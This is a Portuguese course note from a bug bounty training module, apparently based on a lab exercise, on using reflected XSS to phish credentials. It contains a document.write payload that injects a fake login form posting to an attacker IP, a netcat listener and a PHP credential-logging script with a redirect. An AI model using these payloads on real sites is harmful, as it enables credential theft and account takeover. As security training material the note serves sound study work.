---
tipo: curso
notion_id: 1c3b843c69aa813db76bc602f6faecf0
fonte_url: https://app.notion.com/p/1c3b843c69aa813db76bc602f6faecf0
titulo_original: Phishing
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- Cross-Site Scripting (XSS)
- XSS Notes
tags_originais:
- XSS Attacks
ultima_edicao_origem: '2025-03-27T17:42:03.386Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- tema/fraude-e-abuso
- tema/seguranca-web
- estudo/aula
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/Cross-Site Scripting (XSS)/XSS Notes/Phishing 1c3b843c69aa813db76bc602f6faecf0.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar tecnicamente conceitos e recomendações de engenharia social/phishing e cotejar com a fonte original para confirmar escopo.
aliases:
- Phishing - 02f6faecf0
notion_ids_consolidados:
- 1c3b843c69aa813db76bc602f6faecf0
- 1c3b843c69aa818c9c3de1831e81fba7
fontes_notion_consolidadas:
- https://app.notion.com/p/1c3b843c69aa813db76bc602f6faecf0
- https://app.notion.com/p/1c3b843c69aa818c9c3de1831e81fba7
fontes_exportacao_consolidadas:
- 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/Cross-Site Scripting (XSS)/XSS Notes/Phishing 1c3b843c69aa813db76bc602f6faecf0.md
notas_consolidadas:
- 24 - Fatores humanos, fraude e abuso/Fraude e abuso/Phishing - 02f6faecf0.md
- 14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/Cross-Site Scripting (XSS)/Phishing.md
areas_de_origem:
- 24 - Fatores humanos, fraude e abuso
papel_estudo: aula
curso: Bug Bounty Course
modulo: Cross-Site Scripting (XSS)
areas_relacionadas:
- area/fatores-humanos-fraude-e-abuso
---
# Phishing

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#Cross-Site Scripting (XSS)|Bug Bounty Course]]  ·  [[24 - Fatores humanos, fraude e abuso/Mapa - Fatores humanos, fraude e abuso|Fatores humanos, fraude e abuso]]

Tags: XSS Attacks
Página: 7

**Outro tipo muito comum de ataque XSS é um ataque de phishing. Ataques de phishing geralmente utilizam informações que parecem legítimas para enganar as vítimas e fazê-las enviar suas informações sensíveis para o atacante. Uma forma comum de ataques de phishing por XSS é através da injeção de formulários de login falsos que enviam os detalhes de login para o servidor do atacante, o que pode ser usado para fazer login em nome da vítima e obter controle sobre sua conta e informações sensíveis.**

Além disso, suponha que identifiquemos uma vulnerabilidade XSS em uma aplicação web de uma determinada organização. Nesse caso, podemos usar tal ataque como um exercício de simulação de phishing, que também nos ajudará a avaliar a conscientização de segurança dos funcionários da organização, especialmente se eles confiarem na aplicação web vulnerável e não esperarem que ela os prejudique.

### **Descoberta de XSS**

Começamos tentando encontrar a vulnerabilidade XSS na aplicação web em `/phishing` do servidor no final desta seção. Quando visitamos o site, vemos que é um visualizador de imagens online simples, onde podemos inserir um URL de uma imagem e ela será exibida:

![[99 - Anexos/GDS Defence/attachments/8410cea5-26ab-4c2f-9f9a-92bb705611bf/Untitled.png]]

Este tipo de visualizador de imagens é comum em fóruns online e aplicações web semelhantes. Como temos controle sobre o URL, podemos começar usando o payload básico de XSS que temos usado. Mas, quando tentamos esse payload, vemos que nada é executado e recebemos o ícone de URL de imagem quebrado:

![[99 - Anexos/GDS Defence/attachments/42d0170c-b34d-4a57-b509-0b296cce0ff3/Untitled.png]]

Então, devemos executar o processo de Descoberta de XSS que aprendemos anteriormente para encontrar um payload XSS que funcione. Antes de continuar, tente encontrar um payload XSS que execute com sucesso o código JavaScript na página.

**Dica:** Para entender qual payload deve funcionar, tente ver como sua entrada é exibida no código-fonte HTML após adicioná-la.

### **Injeção de Formulário de Login**

Depois de identificar um payload XSS que funcione, podemos prosseguir para o ataque de phishing. Para realizar um ataque de phishing por XSS, devemos injetar um código HTML que exiba um formulário de login na página alvo. Este formulário deve enviar as informações de login para um servidor onde estamos escutando, de forma que, uma vez que um usuário tente fazer login, receberemos suas credenciais.

Podemos facilmente encontrar um código HTML para um formulário de login básico, ou podemos escrever nosso próprio formulário de login. O exemplo a seguir deve apresentar um formulário de login:

```html
<h3>Por favor, faça login para continuar</h3>
<form action=http://OUR_IP>
    <input type="username" name="username" placeholder="Nome de usuário">
    <input type="password" name="password" placeholder="Senha">
    <input type="submit" name="submit" value="Login">
</form>
```

No código HTML acima, `OUR_IP` é o IP da nossa VM, que podemos encontrar com o comando `(ip a)` sob `tun0`. Mais tarde, estaremos escutando neste IP para recuperar as credenciais enviadas pelo formulário. O formulário de login deve parecer o seguinte:

```html
<div>
<h3>Por favor, faça login para continuar</h3>
<input type="text" placeholder="Nome de usuário">
<input type="text" placeholder="Senha">
<input type="submit" value="Login">
<br><br>
</div>
```

Em seguida, devemos preparar nosso código XSS e testá-lo no formulário vulnerável. Para escrever código HTML na página vulnerável, podemos usar a função JavaScript `document.write()`, e usá-la no payload XSS que encontramos anteriormente na etapa de Descoberta de XSS. Uma vez que minificamos nosso código HTML em uma única linha e o adicionamos dentro da função `write`, o código JavaScript final deve ser o seguinte:

```jsx
document.write('<h3>Por favor, faça login para continuar</h3><form action=http://OUR_IP><input type="username" name="username" placeholder="Nome de usuário"><input type="password" name="password" placeholder="Senha"><input type="submit" name="submit" value="Login"></form>');
```

Agora podemos injetar esse código JavaScript usando nosso payload XSS (ou seja, em vez de executar o código JavaScript `alert(window.origin)`). Neste caso, estamos explorando uma vulnerabilidade XSS Refletida, então podemos copiar o URL e nosso payload XSS em seus parâmetros, como fizemos na seção de XSS Refletida, e a página deve parecer a seguinte quando visitarmos o URL malicioso:

![[99 - Anexos/GDS Defence/attachments/56808111-edfb-4309-ba84-360613586d21/Untitled.png]]

### **Limpando**

Podemos ver que o campo URL ainda é exibido, o que derrota nossa linha de "Por favor, faça login para continuar". Então, para encorajar a vítima a usar o formulário de login, devemos remover o campo URL, de forma que elas possam pensar que precisam fazer login para poder usar a página. Para fazer isso, podemos usar a função JavaScript `document.getElementById().remove()`.

![[99 - Anexos/GDS Defence/attachments/5d2800e5-8ec1-474a-95df-5ea3a30a5987/Untitled.png]]

Para encontrar o ID do elemento HTML que queremos remover, podemos abrir o Seletor de Inspetor de Página clicando em `[CTRL+SHIFT+C]` e, em seguida, clicando no elemento que precisamos: Seletor de Inspetor de Página. Como vemos tanto no código-fonte quanto no texto de sobrevoo, o formulário de URL tem o ID `urlform`:

```html
<form role="form" action="index.php" method="GET" id='urlform'>
    <input type="text" placeholder="URL da imagem" name="url">
</form>
```

Então, agora podemos usar este ID com a função `remove()` para remover o formulário de URL:

```jsx
document.getElementById('urlform').remove();
```

Agora, uma vez que adicionarmos esse código ao nosso código JavaScript anterior (após a função `document.write`), podemos usar esse novo código JavaScript em nosso payload:

```jsx
document.write('<h3>Por favor, faça login para continuar</h3><form action=http://OUR_IP><input type="username" name="username" placeholder="Nome de usuário"><input type="password" name="password" placeholder="Senha"><input type="submit" name="submit" value="Login"></form>');document.getElementById('urlform').remove();
```

Quando tentamos injetar nosso código JavaScript atualizado, vemos que o formulário de URL realmente não é mais exibido:

![[99 - Anexos/GDS Defence/attachments/ae9ba37b-076e-40e4-888a-61bcd239510e/Untitled.png]]

Também vemos que ainda há um pedaço do código HTML original deixado após nosso formulário de login injetado. Isso pode ser removido simplesmente comentando-o, adicionando um comentário HTML de abertura após nosso payload XSS:

```html
...PAYLOAD... <!--
```

Como podemos ver, isso remove o restante do código HTML original, e nosso payload deve estar pronto. A página agora parece que requer um login legítimo:

![[99 - Anexos/GDS Defence/attachments/cf956665-25be-47cf-8dc7-41cf32891871/Untitled.png]]

Agora podemos copiar o URL final que deve incluir todo o payload e enviá-lo para nossas vítimas e tentar enganá-las para que usem o formulário de login falso. Você pode tentar visitar o URL para garantir que ele exibirá o formulário de login como pretendido. Também tente fazer login no formulário de login acima e veja o que acontece.

### **Roubo de Credenciais**

Finalmente, chegamos à parte em que roubamos as credenciais de login quando a vítima tenta fazer login no nosso formulário de login injetado. Se você tentou fazer login no formulário de login injetado, provavelmente recebeu o erro `Este site não pode ser alcançado`. Isso ocorre porque, como mencionado anteriormente, nosso formulário HTML foi projetado para enviar a solicitação de login para nosso IP, que deve estar escutando uma conexão. Se não estivermos escutando uma conexão, receberemos um erro de `site não pode ser alcançado`.

Então, vamos iniciar um servidor netcat simples e ver que tipo de solicitação recebemos quando alguém tenta fazer login através do formulário. Para fazer isso, podemos começar a escutar na porta 80 em nosso Pwnbox, da seguinte forma:

Phishing

```bash
Gabriel D@htb[/htb]$ sudo nc -lvnp 80
listening on [any] 80 ...
```

Agora, vamos tentar fazer login com as credenciais `test:test`, e verificar a saída do netcat que recebemos (não se esqueça de substituir `OUR_IP` no payload XSS pelo seu IP real):

Phishing

```bash
connect to [10.10.XX.XX] from (UNKNOWN) [10.10.XX.XX] XXXXX
GET /?username=test&password=test&submit=Login HTTP/1.1
Host: 10.10.XX.XX
...SNIP...
```

Como podemos ver, podemos capturar as credenciais na URL da solicitação HTTP (`/?username=test&password=test`). Se qualquer vítima tentar fazer login com o formulário, receberemos suas credenciais.

No entanto, como estamos apenas escutando com um listener netcat, ele não lidará com a solicitação HTTP corretamente, e a vítima receberia um erro de `Não foi possível conectar`, o que pode levantar algumas suspeitas. Então, podemos usar um script PHP básico que registra as credenciais da solicitação HTTP e depois retorna a vítima para a página original sem qualquer injeção. Nesse caso, a vítima pode pensar que fez login com sucesso e usará o Visualizador de Imagens como pretendido.

O script PHP a seguir deve fazer o que precisamos, e escreveremos em um arquivo na nossa VM que chamaremos de `index.php` e colocaremos em `/tmp/tmpserver/` (não se esqueça de substituir `SERVER_IP` pelo IP do nosso exercício):

```php
<?php
if (isset($_GET['username']) && isset($_GET['password'])) {
    $file = fopen("creds.txt", "a+");
    fputs($file, "Nome de usuário: {$_GET['username']} | Senha: {$_GET['password']}\n");
    header("Location: http://SERVER_IP/phishing/index.php");
    fclose($file);
    exit();
}
?>
```

Agora que temos nosso arquivo `index.php` pronto, podemos iniciar um servidor PHP de escuta, que podemos usar em vez do listener netcat básico que usamos anteriormente:

Phishing

```bash
Gabriel D@htb[/htb]$ mkdir /tmp/tmpserver
Gabriel D@htb[/htb]$ cd /tmp/tmpserver
Gabriel D@htb[/htb]$ vi index.php #nesta etapa escrevemos nosso arquivo index.php
Gabriel D@htb[/htb]$ sudo php -S 0.0.0.0:80
PHP 7.4.15 Development Server (http://0.0.0.0:80) started
```

Vamos tentar fazer login no formulário de login injetado e ver o que obtemos. Vemos que somos redirecionados para a página original do Visualizador de Imagens:

![[99 - Anexos/GDS Defence/attachments/5bf3d789-9ebc-4e3e-af18-cdf13d66e91e/Untitled.png]]

Se verificarmos o arquivo `creds.txt` em nosso Pwnbox, veremos que obtivemos as credenciais de login:

Phishing

```bash
Gabriel D@htb[/htb]$ cat creds.txt
Nome de usuário: test | Senha: test
```

Com tudo pronto, podemos iniciar nosso servidor PHP e enviar o URL que inclui nosso payload XSS para nossa vítima, e uma vez que elas fizerem login no formulário, obteremos suas credenciais e as usaremos para acessar suas contas.
